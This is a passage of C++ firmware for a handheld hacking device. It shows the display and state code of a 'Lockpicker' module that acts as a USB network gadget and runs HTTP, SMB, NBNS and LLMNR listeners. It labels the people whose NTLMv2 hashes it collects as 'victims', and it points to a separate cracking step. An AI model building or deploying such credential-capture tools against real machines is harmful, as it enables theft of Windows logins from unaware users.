    d.drawFastHLine(0, lay::px(d, 15), d.width(), color::Green);
    char line[48];
    d.setText(0xAD55, color::Black, lay::body(d));
    snprintf(line, sizeof line, "DHCP leases: %lu", (unsigned long)usbncm::dhcpLeases());
    d.text(lay::px(d, 6), lay::px(d, 19), line);
    // Counter chips: a 4-up row sized from the live width so it still fills the
    // screen on a wider panel. On the Cardputer this reduces to the V1 x = 6/64/
    // 122/180 at width 55 (margin 6/5, gap 3).
    int cm = lay::px(d, 6), cg = lay::px(d, 3);
    int cw = (d.width() - cm - lay::px(d, 5) - 3 * cg) / 4;
    drawChip(d, cm + 0 * (cw + cg), cw, "HTTP", (uint32_t)httpHits_);
    drawChip(d, cm + 1 * (cw + cg), cw, "407",  (uint32_t)n407_);
    drawChip(d, cm + 2 * (cw + cg), cw, "SMB",  (uint32_t)smbCaptures_);
    drawChip(d, cm + 3 * (cw + cg), cw, "NTLM", (uint32_t)hashCount_);
    d.setText(0x8C51, color::Black, lay::body(d));
    d.text(lay::px(d, 6), lay::px(d, 52), "Victims (dom\\user @ host):");
    int shown = 0;                                                 // newest-first capture list
    for (int i = 0; i < capCount_ && shown < 4; i++) {
      int idx = (capHead_ - 1 - i + kRing * 2) % kRing;
      d.setText(i == 0 ? color::Green : 0xAD55, color::Black, lay::body(d));
      char b[40]; snprintf(b, sizeof b, "%.37s", capLog_[idx]);
      d.text(lay::px(d, 8), lay::px(d, 64) + shown * lay::px(d, 11), b); shown++;
    }
    if (!capCount_) { d.setText(0x632C, color::Black, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 66), "(waiting for an NTLM auth...)"); }
    if (warn) {                                                    // blinking WARN banner
      Color bg = blink ? color::Red : color::Orange;               // red <-> orange
      d.fillRoundRect(lay::px(d, 5), lay::px(d, 50), d.width() - lay::px(d, 10), lay::px(d, 32), lay::px(d, 4), bg);
      d.drawRoundRect(lay::px(d, 5), lay::px(d, 50), d.width() - lay::px(d, 10), lay::px(d, 32), lay::px(d, 4), color::White);
      d.setText(color::Black, bg, lay::body(d));
      d.text(lay::px(d, 14), lay::px(d, 55), "/!\\  NTLMv2 CAPTURE  /!\\");
      char b[48]; snprintf(b, sizeof b, "%s\\%s @ %s",
               lastDomain_.length() ? lastDomain_.c_str() : "?",
               lastUser_.length()   ? lastUser_.c_str()   : "?",
               lastMach_.length()   ? lastMach_.c_str()   : "?");
      d.text(lay::px(d, 14), lay::px(d, 68), b);
    }
    d.setText(0x632C, color::Black, lay::body(d));
    d.text(lay::px(d, 6), d.height() - lay::px(d, 11), "` stop (crack via Crack NTLM)");
    d.flush();
  }

  void drawUnavailable(Display& d) {
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d, 16), theme().taskbarBg);
    d.setText(theme().taskbarText, theme().taskbarBg, lay::title(d)); d.text(lay::px(d, 4), lay::px(d, 2), "Lockpicker");
    d.setText(color::Yellow, color::Black, lay::body(d));
    d.text(lay::px(d, 6), lay::px(d, 24), "USB NCM gadget unavailable.");
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d, 6), lay::px(d, 44), "Enter from a FRESH boot");
    d.text(lay::px(d, 6), lay::px(d, 56), "(before any USB-HID or");
    d.text(lay::px(d, 6), lay::px(d, 68), "SD-on-USB module), on a");
    d.text(lay::px(d, 6), lay::px(d, 80), "board with USB-OTG.");
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d, 6), d.height() - lay::px(d, 12), "` back");
    d.flush();
  }

  bool gadget_ = false;
  WiFiServer http_{80};
  WiFiUDP    nbns_;
  WiFiUDP    llmnr_;
  WiFiServer smb_{445};
  SmbSlot    smbSlots_[SMB_SLOTS];
  int        hashCount_ = 0, httpHits_ = 0, n407_ = 0, smbCaptures_ = 0;
  String     lastUser_, lastDomain_, lastClient_, lastMach_;
  uint8_t    chal_[8] = {0};
  uint32_t   lastDraw_ = 0;
  // V1 victim ring (lpCapLog): up to 6 "domain\user @ machine" entries, newest first.
  static const int kRing = 6;
  char       capLog_[kRing][56] = {};
  int        capHead_ = 0, capCount_ = 0;
  uint32_t   capAt_ = 0;   // millis of last capture (drives the 4.5 s WARN flash)
};

}  // namespace evil
